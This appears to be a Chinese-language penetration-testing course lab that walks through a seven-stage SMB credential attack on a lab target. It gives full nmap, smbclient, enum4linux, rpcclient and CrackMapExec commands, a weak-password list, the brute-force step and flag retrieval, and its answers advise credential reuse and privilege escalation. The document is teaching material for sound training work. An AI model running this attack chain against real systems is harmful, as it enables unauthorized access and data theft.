# 练习 3.5：完整凭据攻击

## 开始之前

练习 3.5 是第 2 章和第 3 章的收官实验。你学到的一切；端口扫描、共享列出、空会话枚举、手动凭据测试、脚本化循环以及 CrackMapExec；都汇聚到一条端到端的攻击链中。这条完整链条展示了真实渗透测试如何展开：有条不紊、多阶段，并且每一步都建立在上一项发现之上。

## 场景

James Mitchell 想看到完整攻击链端到端的演示。你将从仅仅一个目标 IP 地址开始，依次经历初始服务探测、共享枚举、凭据发现和已认证访问。目标是证明你能把之前各个实验中的每项技术串联成一个连续的工作流。

## 你的目标

- 执行从服务发现到数据获取的完整 SMB 凭据攻击链
- 把第 2 章和第 3 章的所有技术组合进一个单一工作流
- 发现多组有效凭据
- 获取 Flag

---

## 背景：完整的 SMB 攻击链

专业的 SMB 评估遵循一个七阶段工作流。每个阶段都为下一阶段提供输入；服务发现告诉你 SMB 正在运行；共享枚举揭示目标；空会话提供用户名；凭据解锁数据。

```mermaid
graph LR
    A["第 1 阶段<br/>服务发现"] --> B["第 2 阶段<br/>共享枚举"]
    B --> C["第 3 阶段<br/>匿名访问测试"]
    C --> D["第 4 阶段<br/>空会话枚举"]
    D --> E["第 5 阶段<br/>用户名提取"]
    E --> F["第 6 阶段<br/>凭据攻击"]
    F --> G["第 7 阶段<br/>已认证访问"]

    style A fill=#2a6496,color:#fff
    style B fill=#2a6496,color:#fff
    style C fill=#2a6496,color:#fff
    style D fill=#2a6496,color:#fff
    style E fill=#2a6496,color:#fff
    style F fill=#d9534f,color:#fff
    style G fill=#6aaa64,color:#fff
```

1. **服务发现**：使用 Nmap 确认目标上正在运行 SMB
2. **共享枚举**：使用 smbclient 列出可用的共享
3. **匿名访问测试**：尝试在没有凭据的情况下连接
4. **空会话枚举**：使用 rpcclient 或 enum4linux 提取信息
5. **用户名提取**：把枚举输出解析成一份干净的字典
6. **凭据攻击**：使用 CrackMapExec 测试用户名/口令组合
7. **已认证访问**：使用有效凭据连接并获取数据

这个七阶段工作流映射了 PTES、OWASP 和 NIST 渗透测试框架中描述的方法论。每个阶段都建立在前一阶段的输出之上。

## 工具入门：编排工作流

本次练习没有新工具。你正在把已经学到的一切编排进一个单一的流水线：

```
nmap → smbclient -L → smbclient -N → rpcclient/enum4linux → grep/cut → crackmapexec → smbclient -U
```

这里的技能不在于任何单条命令；而在于知道在每个阶段该用哪个工具，以及如何把结果从一个阶段传递到下一个阶段。

---

## 操作步骤

### 阶段 1：服务发现

先对 445 端口做一次版本探测扫描，确认 SMB 正在运行并识别协议版本。

!!! kali "用版本扫描确认 SMB"
    `-sV` 标志会探测服务横幅，以便你识别 SMB 协议版本。把 `<target_ip>` 替换为活动实验视图中显示的 IP。

    ```bash
    nmap -sV -p 445 <target_ip>
    ```

    你应当会看到 445 端口开放，并运行着与 SMB 相关的服务。记下版本信息；该目标仅支持 SMBv2/v3。

### 阶段 2：共享发现

使用空会话列出可用的共享。

!!! kali "用空会话列出共享"
    `-L` 标志列出共享，`-N` 跳过匿名空会话的口令提示。

    ```bash
    smbclient -L //<target_ip> -N
    ```

    查看输出。你应当会在列表中看到一个名为 **flag** 的共享。**flag** 共享就是你的目标。同时记下出现的其他任何共享。

### 阶段 3：匿名访问测试

尝试在没有凭据的情况下连接到 flag 共享。

!!! kali "测试对 flag 共享的匿名访问"
    `-N` 标志会尝试在没有口令的情况下建立连接，以查看该共享是否允许匿名访问。

    ```bash
    smbclient //<target_ip>/flag -N
    ```

    你应当会收到 `NT_STATUS_ACCESS_DENIED` 错误。该共享存在，但需要认证。不允许匿名访问；你需要有效凭据才能继续。

### 阶段 4：空会话枚举

尽管该共享已被锁定，空会话枚举仍可能揭示有用的信息。

!!! kali "运行完整的空会话枚举"
    `-a` 标志会针对目标运行 enum4linux 的每一项检查（用户、组、共享和策略）。

    ```bash
    enum4linux -a <target_ip>
    ```

或者用 rpcclient 手动执行同样的枚举。

!!! kali "用 rpcclient 手动枚举用户"
    当你想要比 enum4linux 更快、更有针对性的结果时，空会话会直接查询域用户列表。

    ```bash
    rpcclient -U "" -N <target_ip> -c 'enumdomusers'
    ```

    仔细浏览输出。你应当会找到三个用户名：**admin**、**user1** 和 **test**。这些是目标上配置的账户。

### 阶段 5：用户名提取

把用户名提取到一个干净的字典文件中。字典是枚举与攻击之间的桥梁。

!!! kali "把用户名提取到 users.txt"
    这个管道运行枚举命令，滤除除用户名之外的一切，把它们写入文件，并打印结果。

    ```bash
    rpcclient -U "" -N <target_ip> -c 'enumdomusers' | grep -oP 'user:\[\K[^\]]+' > users.txt
    cat users.txt
    ```

    确认 users.txt 恰好包含三个条目：

    ```
    admin
    user1
    test
    ```

### 阶段 6：凭据攻击

创建一份包含常见弱口令的口令字典。

!!! kali "创建口令字典"
    heredoc 会把七个常见弱口令写入 `passwords.txt`，每行一个。

    ```bash
    cat > passwords.txt << 'EOF'
    password
    admin
    admin123
    test123
    qwerty
    123456
    letmein
    EOF
    ```

现在使用两个字典对目标运行 CrackMapExec。

!!! kali "使用 continue-on-success 对所有用户进行暴力破解"
    `--continue-on-success` 标志会在找到第一组有效凭据后继续测试，从而发现每一个弱账户，而不只是第一个。

    ```bash
    crackmapexec smb <target_ip> -u users.txt -p passwords.txt --continue-on-success
    ```

    在输出中寻找标记为 `[+]` 的行。你应当会看到三次成功认证：

- **admin:admin**
- **user1:password**
- **test:test123**

三个不同的用户，三个不同的弱口令，全都在一次自动化遍历中被发现。

### 阶段 7：已认证访问

使用任意一组有效凭据连接到 flag 共享。

!!! kali "认证到 flag 共享"
    `-U admin%admin` 语法以内联方式提供发现的用户名和口令。

    ```bash
    smbclient //<target_ip>/flag -U admin%admin
    ```

连接后，列出内容、下载 Flag 并断开连接。

!!! kali "从 SMB 会话下载 Flag"
    在 `smb: \>` 提示符下运行这些命令。`ls` 列出共享，`get` 把 `flag.txt` 复制到你的 Kali 目录，`exit` 关闭会话。

    ```bash
    smb: \> ls
    smb: \> get flag.txt
    smb: \> exit
    ```

读取 Flag 文件。

!!! kali "读取下载的 Flag"
    下载的 `flag.txt` 现在位于你的 Kali 工作目录中。

    ```bash
    cat flag.txt
    ```

    Flag 的格式为 `OCR{<flag_here>}`。

---

### 记录你的发现

> **阶段 1；Nmap 输出：**
>
> ```
> (paste your Nmap output here)
> ```
>
> **阶段 2；共享列表：**
>
> ```
> (paste your smbclient -L output here)
> ```
>
> **阶段 3；匿名访问测试：**
>
> ```
> (paste the access denied output here)
> ```
>
> **阶段 4；枚举输出：**
>
> ```
> (paste your enum4linux or rpcclient output here)
> ```
>
> **阶段 5；提取出的用户名：**
>
> ```
> (paste the contents of users.txt here)
> ```
>
> **阶段 6；CrackMapExec 输出：**
>
> ```
> (paste your CrackMapExec output here)
> ```
>
> **发现的有效凭据：**
>
> | 用户名 | 口令 |
> |----------|----------|
> |          |          |
> |          |          |
> |          |          |
>
> **阶段 7；Flag：**
>
> ```
> (paste your flag here)
> ```

---

## 分析问题

花点时间思考这些问题。它们会强化攻击链背后的方法论。

**1. 三个用户有三个不同的口令（admin/admin、user1/password、test/test123）。它们没有一个相同。这说明该组织的口令实践怎样？**

??? note "显示答案"

    没有强制的口令策略或标准。每个用户都独立选择了自己的弱口令。不存在最低复杂性要求。在真实环境中，这表明账户管理是分散的，个人用户被放任自行选择凭据，没有任何组织层面的管控。

**2. 你发现了全部三组凭据。在一次真实的渗透测试中，你接下来会做什么？**

??? note "显示答案"

    把每一组凭据拿到网络上运行的其他服务上测试；RDP、WinRM、MSSQL，以及任何其他需要认证的服务。凭据复用极其常见，第 8 章会深入介绍这项技术。你还会枚举每个账户能访问什么，因为不同用户可能拥有不同的共享权限和权限级别。最后，利用你已经获得的访问权限检查权限提升的机会。

**3. 如果你跳过阶段 4（枚举）、只测试 “admin”，你会找到 admin:admin。为什么测试全部三个用户很重要？**

??? note "显示答案"

    不同用户可能可以访问不同的共享，并拥有不同的权限级别。在真实项目中，服务账户（比如 svc_backup）可能比普通 admin 账户拥有更多访问权限。完整的凭据发现能提供最彻底的评估。止步于第一组有效凭据会让潜在的访问路径未被发现。

**4. 把本次练习的每个阶段映射到你第一次学到该技术时所对应的章或实验。**

??? note "显示答案"

    阶段 1（服务发现）：练习 1.3；版本探测。阶段 2（共享发现）：练习 2.2；共享列出。阶段 3（匿名访问）：练习 2.3；匿名访问。阶段 4（空会话枚举）：练习 2.7-2.8；用户枚举。阶段 5（用户名提取）：练习 3.4；提取技术。阶段 6（凭据攻击）：练习 3.3；CrackMapExec。阶段 7（已认证访问）：练习 3.1；已认证访问。这个收官实验中的每项技能都建立在你已经练习过的内容之上。

---

## 关键要点

- 完整的 SMB 攻击链有七个阶段，每个阶段都建立在上一阶段之上
- 多组有效凭据很常见；始终使用 `--continue-on-success` 把它们全部找出
- 本次练习把练习 1.3、2.2、2.3、2.7、3.3 和 3.4 中的技术组合进一个工作流
- 在真实项目中，发现的凭据应当拿到网络上的每个服务上测试（第 8 章会介绍）
- 这套方法论（发现、枚举、攻击、访问）适用于每种协议，而不只是 SMB
- 你已经掌握了从侦察到利用的 SMB 全部内容。下一章会把类似的技术应用到一个完全不同的协议；远程桌面协议（RDP）。
